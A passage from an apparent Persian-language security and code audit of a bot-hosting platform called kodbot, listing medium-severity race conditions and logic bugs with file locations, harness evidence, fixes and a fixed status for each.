- **توضیح مشکل:** وضعیت درخواست با SELECT خوانده و سپس بدون شرط AND status='pending' به approved تغییر می‌کند. هر مدیر پیام جداگانه با دکمه‌ی تأیید دارد؛ با دو مدیر یا دوبار کلیک، دو worker هم‌زمان از بررسی عبور می‌کنند. maintenance() انحصاری نیست (فقط افزودن به یک set) و bot_op_lock گرفته نمی‌شود، پس هر دو start_bot_process را اجرا می‌کنند: Popen دوم bot_processes[bot_id] و pid ذخیره‌شده در DB را بازنویسی می‌کند و پروسه‌ی اول یتیم می‌ماند (از UI قابل توقف نیست و دو نمونه با یک توکن polling ربات کاربر را مختل می‌کنند)، به‌علاوه دو بکاپ، دو auto_install هم‌زمان pip و دو stream_logs. همچنین req['type'] بررسی نمی‌شود: admin_approve_deploy با شناسه‌ی یک درخواست deploy_update ربات را با کد قدیمی running می‌کند، درخواست آپدیت را approved علامت می‌زند و pending_dir را رها می‌کند. در مقابل update.py L282-L291 claim اتمیک دارد.
- **شرایط وقوع:** دو مدیر (ADMIN_IDS چندتایی) یا دوبار کلیک سریع روی «✅ تایید» یک درخواست؛ یا callback اشتباه/دست‌ساز مدیر با req_id از نوع دیگر.
- **تأثیر احتمالی:** پروسه‌ی تکراری و کنترل‌نشده‌ی کد کاربر، مصرف منابع، ناسازگاری وضعیت؛ در حالت type-confusion از دست رفتن درخواست آپدیت و نشت دیسک.
- **دلیل قرار گرفتن در سطح متوسط:** مشکل هم‌روندی واقعی با اثر محدود که به اقدام مدیر نیاز دارد؛ متوسط.
- **راهکار اصلاح:** claim اتمیک: UPDATE pending_requests SET status='processing' WHERE id=? AND type='deploy' AND status='pending' و ادامه فقط با rowcount==1؛ سپس عملیات داخل bot_operation(bot_id) (نه فقط maintenance) با بررسی وجود ربات و status='pending'؛ در پایان approved یا failed. یک helper مشترک claim برای deploy و update (و سایر انواع) استفاده شود (G3-H04).
- **شواهد:** deploy.py L243-L248: req = SELECT * FROM pending_requests WHERE id=? سپس if not req or req['status'] != 'pending'؛ L256-L266 بدون شرط وضعیت؛ services/hosting/locks.py L41-L50 (maintenance فقط set) و L27-L38 (bot_op_lock استفاده نشده)؛ process.py start_bot_process خط bot_processes[bot_id] = proc و UPDATE pid؛ update.py L282-L291 الگوی صحیح.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-12 — شرط مسابقه در آپلود هم‌زمان چند فایل: ساخت چند staging و گم شدن فایل‌ها یا نقطه‌ی ورود

- **دسته:** همزمانی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-06
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/upload.py` — _handle_project_upload (L80-L218؛ خواندن state در L85-L86، ساخت staging در L113-L121، set_state در L148-L156 و L196)
- **توضیح مشکل:** راهنمای ربات کاربر را به ارسال چند فایل تشویق می‌کند؛ هر document یک update جداست و در ThreadPoolExecutor موازی اجرا می‌شود. تابع state را می‌خواند، روی کپی data کار می‌کند و در پایان کل data را با set_state بازنویسی می‌کند (read-modify-write بدون قفل). در اولین آپلود (بدون staging_id) هر handler یک new_staging_dir جدا می‌سازد و فایل‌ها در دو staging متفاوت نوشته می‌شوند؛ آخرین set_state برنده است، پس فایلی که کاربر برایش «✅ اضافه شد» گرفته از پروژه غایب می‌شود یا entry گم می‌شود (state به wait برمی‌گردد یا entry به staging دیگر اشاره می‌کند و deploy_submit «نشست منقضی» می‌دهد). حتی با staging مشترک، به‌روزرسانی entry/mode یک handler با set_state دیگری بازنویسی می‌شود. staging بازنده تا ۲۴ ساعت روی دیسک می‌ماند.
- **شرایط وقوع:** ارسال هم‌زمان چند فایل (انتخاب چندتایی در کلاینت) در جریان استقرار یا آپدیت.
- **تأثیر احتمالی:** ثبت/اعمال پروژه‌ی ناقص؛ در آپدیت، نسخه‌ی ناقص جایگزین کل کد قبلی می‌شود (فایل‌های غایب حذف می‌شوند)؛ شکست جریان و نشت دیسک.
- **دلیل قرار گرفتن در سطح متوسط:** مسئله‌ی هم‌روندی با الگوی استفاده‌ی رایج و اثر بر صحت داده‌ی کاربر، ولی محدود به جریان همان کاربر؛ متوسط.
- **راهکار اصلاح:** یک قفل per-user (dict از threading.Lock با guard، مانند locks._get_bot_op_lock) در upload.py که کل _handle_project_upload (از get_state تا set_state، شامل دانلود و استخراج) را دربر گیرد؛ handle_deploy_entry_pick و submitها نیز همان قفل را بگیرند. راه‌حل کلی‌تر در سطح dispatch در G3-H01 آمده است.
- **شواهد:** upload.py L85-L86 get_state و dict(state['data'])؛ L113-L120 new_staging_dir وقتی staging_id نیست؛ L196 set_state(user_id, new_state, data)؛ db/user_state.py L12-L19 set_state کل data را با ON CONFLICT DO UPDATE جایگزین می‌کند؛ app.py L105-L109 executor.submit برای هر update بدون ترتیب per-user.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-13 — دور زدن سقف کتابخانه‌ی پلن با درخواست‌های pending و تایید تکراری → اجرای همزمان نامحدود pip و اسپم مدیران

- **دسته:** همزمانی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-07
- **فایل و محل دقیق:**
  - `kodbot/handlers/libraries.py` — handle_install_lib_name (L79-L99, L117-L129) + handle_admin_approve_lib (L151-L172) + handle_admin_reject_lib (L185-L197)
- **فایلهای مرتبط دیگر:** `kodbot/access/plans.py`, `kodbot/handlers/routes/admin.py`
- **توضیح مشکل:** check_plan_limit فقط رکوردهای status='installed' را می‌شمارد، پس کاربر free (سقف ۱) می‌تواند هر تعداد درخواست pending ثبت کند (هر کدام پیام به همه‌ی مدیران) و برای کتابخانه‌های تاییدشده هر تعداد ترد pip همزمان راه بیندازد. کامنت «رفع باگ #۱۹» این race را حل‌شده معرفی می‌کند که درست نیست. handle_admin_approve_lib قبل از شروع ترد وضعیت را از pending خارج نمی‌کند؛ دو کلیک/دو مدیر دو نصب همزمان، و رد همزمان با نصب، وضعیت ناسازگار (rejected سپس installed) ایجاد می‌کند. نوع درخواست (type='install_lib') هم بررسی نمی‌شود.
- **شرایط وقوع:** تکرار سریع install_lib → نام کتابخانه؛ یا دو کلیک روی «تایید و نصب»؛ یا تایید و رد همزمان توسط دو مدیر.
- **تأثیر احتمالی:** مصرف CPU/RAM/دیسک با pipهای موازی (هر کدام تا ۱۲۰ ثانیه)، اسپم مدیران، پیام‌های متناقض به کاربر، عبور از سقف پلن.
- **دلیل قرار گرفتن در سطح متوسط:** دور زدن محدودیت و race محدود با پیامد DoS جزئی؛ به دسترسی غیرمجاز به داده منجر نمی‌شود.
- **راهکار اصلاح:** در check_plan_limit('libraries') درخواست‌های pending را هم بشمار (یا یک درخواست pending در هر لحظه برای هر کاربر). در approve به‌صورت اتمیک claim کن: 'UPDATE pending_requests SET status='processing' WHERE id=? AND status='pending' AND type='install_lib'' و فقط اگر rowcount==1 ترد را شروع کن؛ در reject_lib_reason (routes/admin.py) هم همین شرط pending را اعمال کن. یک Semaphore سراسری برای تعداد pipهای همزمان اضافه شود.
- **شواهد:** Harness: کاربر free فعال ۵ بار install_lib + نام → ۵ ردیف pending_requests و ۵ پیام به مدیر 111. دو بار cb(111,'admin_approve_lib:1') با pip کند → len(subprocess.calls)=2.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-14 — start_bot_process پروسه‌ی زنده‌ی قبلی را بدون توقف بازنویسی می‌کند؛ پروسه‌ی تکراری یتیم و غیرقابل‌کنترل

- **دسته:** همزمانی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-06
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — start_bot_process (L152-L161)؛ handlers/hosting/deploy.handle_admin_approve_deploy (L243-L271)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/deploy.py`
- **توضیح مشکل:** start_bot_process بدون بررسی bot_processes[bot_id] موجود، پروسه‌ی جدید می‌سازد و مرجع قبلی را جایگزین می‌کند. handle_admin_approve_deploy وضعیت pending را غیراتمی چک می‌کند (SELECT سپس UPDATE بدون AND status='pending') و فقط maintenance() را می‌گیرد نه bot_operation؛ دو کلیک هم‌زمان (۱۶ worker در ThreadPool) یا تأیید هم‌زمان با ری‌استارت کاربر دو پروسه می‌سازد. پروسه‌ی اول دیگر در bot_processes نیست و pid آن هم در DB بازنویسی شده، پس توقف/حذف فقط پروسه‌ی دوم را می‌کشد.
- **شرایط وقوع:** دو بار زدن «✅ تایید» توسط یک یا دو ادمین هم‌زمان، یا ری‌استارت کاربر بلافاصله پس از تأیید.
- **تأثیر احتمالی:** دو نمونه از ربات با یک توکن (تداخل getUpdates)، پروسه‌ی یتیم که حتی پس از «حذف ربات» به اجرای کد کاربر ادامه می‌دهد و منابع مصرف می‌کند.
- **دلیل قرار گرفتن در سطح متوسط:** مشکل هم‌زمانی محدود به شرایط خاص ولی با اثر ماندگار = متوسط.
- **راهکار اصلاح:** در start_bot_process اگر پروسه‌ی زنده‌ای برای bot_id ثبت است ابتدا _terminate_bot_process شود (یا خطا برگردد)؛ در handle_admin_approve_deploy به‌جای maintenance() از bot_operation(bot_id) استفاده و UPDATE pending_requests ... WHERE id=? AND status='pending' با بررسی rowcount به‌عنوان claim اتمی انجام شود.
- **شواهد:** هارنس: دو فراخوانی پیاپی start_bot_process(1, ...) سپس stop_bot_service → 'first proc still alive (returncode None)? True | second terminated: -15'، 'first still referenced? False'. deploy.py L246 'if not req or req['status'] != 'pending'' و L262-L265 'UPDATE pending_requests SET status='approved' WHERE id=?' بدون شرط وضعیت؛ L255 'with maintenance(bot_id):'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-15 — _mark_locked اتمیک نیست (SELECT سپس UPSERT) و قفل رسیدگی تکراری را تضمین نمی‌کند

- **دسته:** همزمانی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G8-10
- **فایل و محل دقیق:**
  - `kodbot/services/request_locks.py` — _mark_locked (L18-L34)
- **توضیح مشکل:** دو ترد همزمان هر دو SELECT را بدون ردیف می‌بینند و هر دو 'INSERT ... ON CONFLICT DO UPDATE' اجرا می‌کنند و هر دو True برمی‌گردانند؛ DO UPDATE حتی تصمیم قبلی را بازنویسی می‌کند.
- **شرایط وقوع:** دو مدیر یا دو کلیک همزمان روی تایید/رد بازوی استور (bot_store.py L85, L123) در ThreadPoolExecutor(16).
- **تأثیر احتمالی:** تایید و رد همزمان یک درخواست، ارسال همگانی تکراری «بازوی منتخب جدید» به همه‌ی کاربران.
- **دلیل قرار گرفتن در سطح متوسط:** race محدود به اقدامات مدیر ولی با پیامد قابل‌مشاهده برای همه‌ی کاربران.
- **راهکار اصلاح:** یک دستور اتمیک: 'INSERT INTO admin_request_locks(...) VALUES(...) ON CONFLICT(scope,ref_id) DO UPDATE SET ... WHERE admin_request_locks.decision IS NULL' و بازگرداندن cur.rowcount == 1؛ حذف SELECT جداگانه و فراخوانی _ensure_request_lock_table.
- **شواهد:** کد L22-L33: row = conn.execute('SELECT decision ...').fetchone(); if row and row['decision']: return False; conn.execute('INSERT ... ON CONFLICT(scope, ref_id) DO UPDATE SET decision=excluded.decision ...') — check-then-act بدون قفل/شرط.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-16 — بعد از ری‌استارت، مدیران افزوده‌شده (extra) در settings.ADMIN_IDS نیستند و اعلان‌های تأیید را دریافت نمی‌کنند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-08
- **فایل و محل دقیق:**
  - `kodbot/access/admins.py` — sync_admin_globals (L22-L24)؛ app.main
- **فایلهای مرتبط دیگر:** `kodbot/app.py`, `kodbot/handlers/hosting/deploy.py`, `kodbot/handlers/hosting/update.py`, `kodbot/handlers/libraries.py`, `kodbot/handlers/routes/community.py`, `kodbot/handlers/web/tools.py`, `kodbot/services/reports.py`
- **توضیح مشکل:** settings.ADMIN_IDS در import فقط از env پر می‌شود و sync_admin_globals فقط در /start مدیر یا تغییر مدیران صدا زده می‌شود. چندین ماژول برای ارسال درخواست‌های تأیید (استقرار، آپدیت، کتابخانه، تیکت، چالش، آمار هفتگی) از settings.ADMIN_IDS استفاده می‌کنند، در حالی که is_admin از get_admin_ids استفاده می‌کند.
- **شرایط وقوع:** ری‌استارت سرویس تا زمانی که یک مدیر /start نزند.
- **تأثیر احتمالی:** مدیران extra درخواست‌های استقرار/آپدیت/تیکت را نمی‌بینند؛ درخواست‌ها بی‌پاسخ می‌مانند.
- **دلیل قرار گرفتن در سطح متوسط:** ناسازگاری محدود بین ماژول‌ها با اثر عملیاتی.
- **راهکار اصلاح:** بعد از اصلاح G7-01، sync_admin_globals() در app.main پس از init_db صدا زده شود؛ بهتر است مصرف‌کننده‌های settings.ADMIN_IDS برای اعلان به get_admin_ids() (مثل services/notifications) مهاجرت کنند.
- **شواهد:** Harness: extra_admin_ids=[444] در DB → Harness تازه روی همان DATA_DIR → settings.ADMIN_IDS=[111] در حالی که get_admin_ids()=[111, 444] و is_admin(444)=True. مصرف‌کننده‌ها: hosting/deploy.py L195، hosting/update.py L198، handlers/libraries.py L112/L118، routes/community.py L188/L224، web/tools.py L192، services/reports.py L87/L110/L121.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-17 — حذف آخرین کانال اجباری ممکن نیست؛ کانال پیش‌فرض @koddan دوباره اعمال می‌شود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-10, G5-08
- **فایل و محل دقیق:**
  - `kodbot/access/membership.py` — get_required_channels (L14-L26)
  - `kodbot/handlers/admin/managers.py` — handle_admin_remove_channel (L171-L185)، handle_admin_add_channel (L149-L168)؛ ریشه در access/membership.get_required_channels (L14-L26)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/managers.py`
- **توضیح مشکل:** set_required_channels([]) لیست خالی ذخیره می‌کند، اما get_required_channels لیست خالی را falsy می‌گیرد و به channel_username/@koddan برمی‌گردد. پیام «✅ کانال حذف شد» نمایش داده می‌شود ولی همان کانال همچنان اجباری است؛ شاخه‌ی `if not channels: return True` در verify_required_channels و متن «هیچ کانالی ثبت نشده است» در managers هرگز اجرا نمی‌شوند.
  - _جنبهی تکمیلی (G5-08):_ وقتی لیست required_channels خالی می‌شود، get_required_channels به‌خاطر `if channels:` لیست خالی را falsy می‌گیرد و به channel_username/settings.CHANNEL_USERNAME ('@koddan') برمی‌گردد. پس مدیر نمی‌تواند عضویت اجباری را خاموش کند یا آخرین کانال را حذف کند و کانالی که خودش حذف کرده دوباره اجباری می‌شود. handle_admin_remove_channel وجود کانال و خالی نبودن ورودی را هم بررسی نمی‌کند (برای ورودی خالی پیام «کانال `@` حذف شد» می‌دهد). handle_admin_add_channel قالب یوزرنیم را بررسی نمی‌کند.
- **شرایط وقوع:** مدیر از پنل «حذف کانال» آخرین کانال را حذف کند.
- **تأثیر احتمالی:** مدیر نمی‌تواند الزام عضویت را غیرفعال کند و رفتار با پیام پنل متناقض است.
- **دلیل قرار گرفتن در سطح متوسط:** باگ منطقی محدود در تنظیمات مدیر.
- **راهکار اصلاح:** بین «تنظیم نشده» (None) و «لیست خالی» تمایز گذاشته شود: اگر required_channels وجود دارد (حتی خالی) همان برگردانده شود؛ fallback به channel_username فقط وقتی کلید وجود ندارد. سازگاری: DBهای قدیمی بدون کلید رفتار فعلی را حفظ می‌کنند.
- **شواهد:** Harness: get_required_channels()=['@koddan'] → admin_remove_channel + '@koddan' → پیام «✅ کانال `@koddan` حذف شد.» → get_required_channels()=['@koddan'] و verify_required_channels(222) همچنان getChatMember با chat_id '@koddan' صدا زد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-18 — check_activation در حالت 'ready' کاربر را فعال نمی‌کند؛ کاربر واجد شرایط با /start منو می‌بیند ولی گیر می‌کند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-09
- **فایل و محل دقیق:**
  - `kodbot/access/membership.py` — check_activation (L61-L76)؛ handlers/start.py L36-L38؛ router.handle_message L134-L154
- **فایلهای مرتبط دیگر:** `kodbot/handlers/router.py`, `kodbot/handlers/start.py`, `kodbot/services/invites.py`
- **توضیح مشکل:** وقتی دعوت‌ها کافی و عضویت کانال تأیید شود، check_activation فقط channel_joined=1 می‌کند و (True,'ready') برمی‌گرداند. start.py در این حالت منوی اصلی را نشان می‌دهد ولی activate_user را صدا نمی‌زند؛ router.handle_message برای ok=True هیچ پیامی نمی‌فرستد. فقط callbackهای check_activation/joined_channel فعال می‌کنند. چون process_invite دعوت‌کننده‌ای را که channel_joined=0 دارد فعال نمی‌کند و در مسیر need_invites عضویت چک نمی‌شود، این مسیر برای کاربر جدید معمول است.
- **شرایط وقوع:** کاربر جدید /start → پیام دعوت؛ یک نفر با لینکش عضو شود؛ کاربر دوباره /start بزند.
- **تأثیر احتمالی:** کاربر منو را می‌بیند اما deploy_new و install_lib با «ابتدا ربات را فعال کنید!» رد می‌شوند و پیام‌های متنی بی‌پاسخ می‌مانند؛ تنها راه، پیدا کردن دکمه‌ی «بررسی وضعیت» در پیام قدیمی است.
- **دلیل قرار گرفتن در سطح متوسط:** باگ منطقی در مسیر onboarding با راه‌حل جانبی محدود.
- **راهکار اصلاح:** قرارداد واحد: check_activation در حالت ready خودش is_active=1 را (با UPDATE ... WHERE is_blocked=0) ثبت کند یا start.py و router برای ok و reason=='ready' activate_user را صدا بزنند؛ هم‌زمان UPDATE تکراری channel_joined (L73-L75) حذف شود.
- **شواهد:** Harness: user 5 /start، سپس invite_count=1، سپس /start → پیام «👋 F L عزیز، خوش آمدید! … به کدبات خوش آمدید» با منو؛ is_active در DB = 0؛ callback deploy_new → answerCallbackQuery «ابتدا ربات را فعال کنید!»؛ پیام 'hello' → هیچ فراخوانی sendMessage.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-19 — تنظیمات REQUIRED_INVITES، INVITE_BASE و CHANNEL_USERNAME بعد از ری‌استارت به پیش‌فرض کد برمی‌گردند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-07, G5-07
- **فایل و محل دقیق:**
  - `kodbot/config/settings.py` — L16-L18؛ app.main (L41-L48)
  - `kodbot/handlers/admin/settings.py` — handle_admin_settings (L22)، handle_change_invite_base (L53)، handle_change_required_invites (L66)؛ نوشتن در routes/admin.py route_state (L462-L478)؛ مصرف در access/membership.check_activation (L68)، services/invites.get_invite_link (L14)
- **فایلهای مرتبط دیگر:** `kodbot/app.py`, `kodbot/handlers/admin/settings.py`, `kodbot/handlers/router.py`, `kodbot/handlers/routes/admin.py`, `kodbot/services/invites.py`, `kodbot/services/pricing.py`
- **توضیح مشکل:** routes/admin.py مقدار را هم با set_setting ذخیره و هم settings.X را عوض می‌کند، اما در شروع برنامه هیچ کدی required_invites/invite_base/channel_username را از admin_settings به settings بار نمی‌کند (فقط قیمت‌ها load می‌شوند). check_activation و process_invite از settings.REQUIRED_INVITES، get_invite_link از settings.INVITE_BASE و router (L151) از settings.CHANNEL_USERNAME استفاده می‌کنند، در حالی که پنل تنظیمات get_setting را نشان می‌دهد.
  - _جنبهی تکمیلی (G5-07):_ route_state هم set_setting('required_invites'/'invite_base') و هم settings.REQUIRED_INVITES/INVITE_BASE را در حافظه تنظیم می‌کند، اما هیچ کدی هنگام شروع (برخلاف load_saved_prices_into_plans برای قیمت‌ها) این مقادیر را از DB بار نمی‌کند. بعد از هر ری‌استارت یا deploy، check_activation و get_invite_link دوباره با مقادیر کد (۱ و https://ble.ir/kodbot?start=) کار می‌کنند، در حالی که پنل تنظیمات (این فایل) مقدار ذخیره‌شده‌ی DB را نشان می‌دهد. همین مشکل برای settings.CHANNEL_USERNAME هم هست که router.py برای لینک کانال استفاده می‌کند.
- **شرایط وقوع:** مدیر تعداد دعوت لازم یا لینک دعوت را تغییر دهد و سرویس ری‌استارت/دیپلوی شود.
- **تأثیر احتمالی:** قوانین فعال‌سازی بی‌صدا عوض می‌شوند (مثلاً از ۴ به ۱)، لینک‌های دعوت به ربات قدیمی اشاره می‌کنند، پنل مقدار متفاوت از رفتار واقعی نشان می‌دهد.
- **دلیل قرار گرفتن در سطح متوسط:** ناسازگاری محدود بین ماژول‌ها و از دست رفتن تنظیمات مدیر بدون از دست رفتن داده.
- **راهکار اصلاح:** یک تابع load_runtime_settings() (در access یا services، نه config برای رعایت لایه‌ها) که در app.main بعد از init_db مقدارهای ذخیره‌شده را با اعتبارسنجی (int برای required_invites) روی settings اعمال کند؛ router.py L151 هم از get_required_channels استفاده کند.
- **شواهد:** Harness: set_setting('required_invites','4') و set_setting('invite_base','https://ble.ir/newbot?start=') → Harness تازه روی همان DATA_DIR (شبیه ری‌استارت) + init_db + load_saved_prices_into_plans → settings.REQUIRED_INVITES=1، INVITE_BASE='https://ble.ir/kodbot?start='، get_invite_link(5)='https://ble.ir/kodbot?start=5'؛ کاربر با invite_count=1 → check_activation=(True,'ready').
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-20 — در تأیید استقرار، ربات پیش از نصب کتابخانه‌ها اجرا می‌شود؛ کرش ImportError و رسیدن به سقف ری‌استارت

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-07, G2-03
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_admin_approve_deploy (L254-L300؛ start_bot_process در L271، auto_install_bot_requirements در L296)
  - `kodbot/services/hosting/requirements.py` — auto_install_bot_requirements (L169-L233)؛ فراخوان: kodbot/handlers/hosting/deploy.py handle_admin_approve_deploy (L271 و L296)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/requirements.py`
- **توضیح مشکل:** ربات داخل maintenance اجرا می‌شود و فقط پس از آن auto_install_bot_requirements در thread جداگانه pip install (هر کتابخانه تا ۱۲۰ ثانیه) را شروع می‌کند. اولین اجرای هر ربات با وابستگی خارجی با ImportError می‌میرد؛ watchdog هر ۳۰ ثانیه و حداکثر ۵ بار (MAX_RESTART_ATTEMPTS) بازراه‌اندازی می‌کند و اگر نصب بیش از حدود ۲.۵ دقیقه طول بکشد، ربات به error می‌رود و کاربر پیام «به‌طور مکرر کرش می‌کند» می‌گیرد، درحالی‌که پیش‌تر «تایید و اجرا شد» دریافت کرده است. مسیرهای redeploy و update برعکس ابتدا install_bot_requirements_sync و سپس اجرا را انجام می‌دهند. علاوه بر این auto_install برخلاف install_bot_requirements_sync وجود نصب قبلی را بررسی نمی‌کند و ردیف تکراری در library_installs درج می‌کند (سقف کتابخانه‌ی کاربر دوبار مصرف می‌شود).
  - _جنبهی تکمیلی (G2-03):_ handle_admin_approve_deploy اول start_bot_process را اجرا می‌کند و بعد auto_install_bot_requirements را در یک ترد daemon شروع می‌کند؛ این ترد هیچ قفل bot_operation/maintenance نمی‌گیرد و پس از نصب هم ربات را ری‌استارت نمی‌کند. ربات با ModuleNotFoundError می‌میرد؛ watchdog هر ۳۰ ثانیه و حداکثر ۵ بار (MAX_RESTART_ATTEMPTS) دوباره اجرا می‌کند و اگر نصب (هر کتابخانه تا ۱۲۰ ثانیه) طول بکشد وضعیت ربات 'error' می‌شود. در مسیرهای update و redeploy همین مشکل با install_bot_requirements_sync پیش از اجرا حل شده است.
- **شرایط وقوع:** تأیید هر ربات جدیدی که کتابخانه‌ی غیر stdlib دارد (requirements.txt یا import).
- **تأثیر احتمالی:** شکست اولین استقرار یا ماندن در وضعیت error، نیاز به «استقرار دوباره»ی دستی، پیام گمراه‌کننده و مصرف نادرست سقف کتابخانه.
- **دلیل قرار گرفتن در سطح متوسط:** باگ منطقی در مسیر اصلی استقرار که دستی قابل بازیابی است؛ متوسط.
- **راهکار اصلاح:** کار سنگین پس از claim (G3-03) با _run_async به پس‌زمینه برود و داخل bot_operation به ترتیب: install_bot_requirements_sync(bot_id, file_path, user_id, 120) ← _reset_restart_counters ← start_bot_process ← status running یا error بر اساس نتیجه ← create_bot_backup ← پیام به مدیر و کاربر با گزارش نصب (مشابه _do_redeploy). فراخوانی auto_install_bot_requirements از این مسیر حذف شود (سایر فراخوان‌ها جداگانه بررسی شوند).
- **شواهد:** deploy.py L271 start_bot_process داخل with maintenance و L296 auto_install_bot_requirements پس از آن؛ services/hosting/requirements.py L169-L233 (اجرای thread، بدون بررسی already) در مقابل L111-L118 که already را بررسی می‌کند؛ tasks/watchdog.py L63-L71 و config/constants.py L8 (MAX_RESTART_ATTEMPTS=5)؛ lifecycle.py L134-L137 و updates.py L149-L160 ترتیب نصب سپس اجرا.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-21 — mappingهای کتابخانه‌ی اختصاصی هرگز ذخیره نمی‌شوند؛ کتابخانه همیشه با mapping خالی ثبت می‌شود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-07, G8-15
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/libraries.py` — route_state شاخه custom_lib_mappings (L95-L123)
  - `kodbot/handlers/routes/libraries.py` — route_state custom_lib_mappings (L95-L121)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/libraries.py`
- **توضیح مشکل:** در شاخه‌ی افزودن mapping، دیکشنری mappings از state خوانده و در حافظه تغییر داده می‌شود ولی set_state برای ذخیره‌ی آن صدا زده نمی‌شود. get_state در هر پیام JSON را دوباره از دیتابیس می‌خواند، پس تغییرات از دست می‌رود و هنگام «ذخیره» مقدار mappings همان {} اولیه است. کاربر پیام «✅ N mapping اضافه شد» را می‌بیند در حالی که چیزی ذخیره نشده است.
  - _جنبهی تکمیلی (G8-15):_ در شاخه‌ی افزودن mapping، dict حاصل از state['data']['mappings'] در حافظه تغییر می‌کند ولی set_state دوباره صدا زده نمی‌شود؛ در پیام بعدی state از DB خوانده می‌شود و mappings خالی است، پس با «ذخیره» همیشه '{}' ذخیره می‌شود در حالی که به کاربر «✅ N mapping اضافه شد» نمایش داده می‌شود.
- **شرایط وقوع:** هر کاربری که کتابخانه‌ی اختصاصی بسازد و mapping وارد کند.
- **تأثیر احتمالی:** قابلیت کتابخانه‌ی اختصاصی عملاً کار نمی‌کند و ورودی کاربر بی‌صدا از بین می‌رود (پیام موفقیت گمراه‌کننده).
- **دلیل قرار گرفتن در سطح متوسط:** خرابی کامل یک قابلیت غیرهسته‌ای بدون اثر امنیتی؛ «متوسط».
- **راهکار اصلاح:** پس از به‌روزرسانی mappings در همان شاخه، set_state(user_id, 'custom_lib_mappings', state['data']) فراخوانی شود (همراه با سقف تعداد/طول mappingها – H06).
- **شواهد:** libraries.py(routes) L114-L121: mappings = state["data"]["mappings"]; for line in parts_lines: ... mappings[k.strip()] = v.strip(); added += 1; send_message(...) — هیچ set_state در این شاخه نیست. db/user_state.get_state L21-L26 هر بار از DB می‌خواند. شاخه‌ی «ذخیره» (L96-L111) mappings = state["data"]["mappings"] را INSERT می‌کند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-22 — دعوت برای کاربران قدیمی هم شمرده می‌شود (نبود بررسی «کاربر جدید») و inviter بررسی نمی‌شود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-13, G8-17
- **فایل و محل دقیق:**
  - `kodbot/handlers/start.py` — handle_start (L21-L26)؛ ریشه در services/invites.process_invite (L20-L44) و ترتیب upsert در router.handle_message (L91)
  - `kodbot/services/invites.py` — process_invite (L20-L44)
- **فایلهای مرتبط دیگر:** `kodbot/db/users.py`, `kodbot/handlers/router.py`, `kodbot/services/invites.py`
- **توضیح مشکل:** handle_start پس از upsert_user برای هر payload عددی غیر از خود کاربر process_invite را صدا می‌زند. process_invite فقط invited_by خالی را چک می‌کند، پس هر کاربر قدیمی که تاکنون دعوت‌کننده نداشته (همه‌ی کاربرانی که مستقیم آمده‌اند) با یک /start <id> به هر شناسه‌ای نسبت داده می‌شود و invite_count و ۵ امتیاز به آن شناسه می‌رسد. وجود inviter، مسدود نبودن او و جدید بودن کاربر بررسی نمی‌شود؛ شناسه‌ی ناموجود هم در invited_by ثبت می‌شود و کاربر را برای همیشه از دعوت واقعی محروم می‌کند.
  - _جنبهی تکمیلی (G8-17):_ تنها شرط، خالی بودن invited_by است؛ کاربری که مدت‌ها پیش مستقیم عضو شده می‌تواند با '/start <id>' به هر کسی invite_count و ۵ امتیاز بدهد (حتی دعوت متقابل). وجود inviter بررسی نمی‌شود و invited_by به شناسه‌ی ناموجود تنظیم می‌شود.
- **شرایط وقوع:** کاربران موجود (یا دو حساب موجود به‌صورت متقابل) /start <user_id> بفرستند.
- **تأثیر احتمالی:** دور زدن شرط فعال‌سازی REQUIRED_INVITES با کاربران قدیمی، امتیازسازی، و تحریف آمار دعوت/برترین دعوت‌کننده.
- **دلیل قرار گرفتن در سطح متوسط:** دور زدن قاعده‌ی فعال‌سازی و امتیاز با اثر محدود؛ «متوسط».
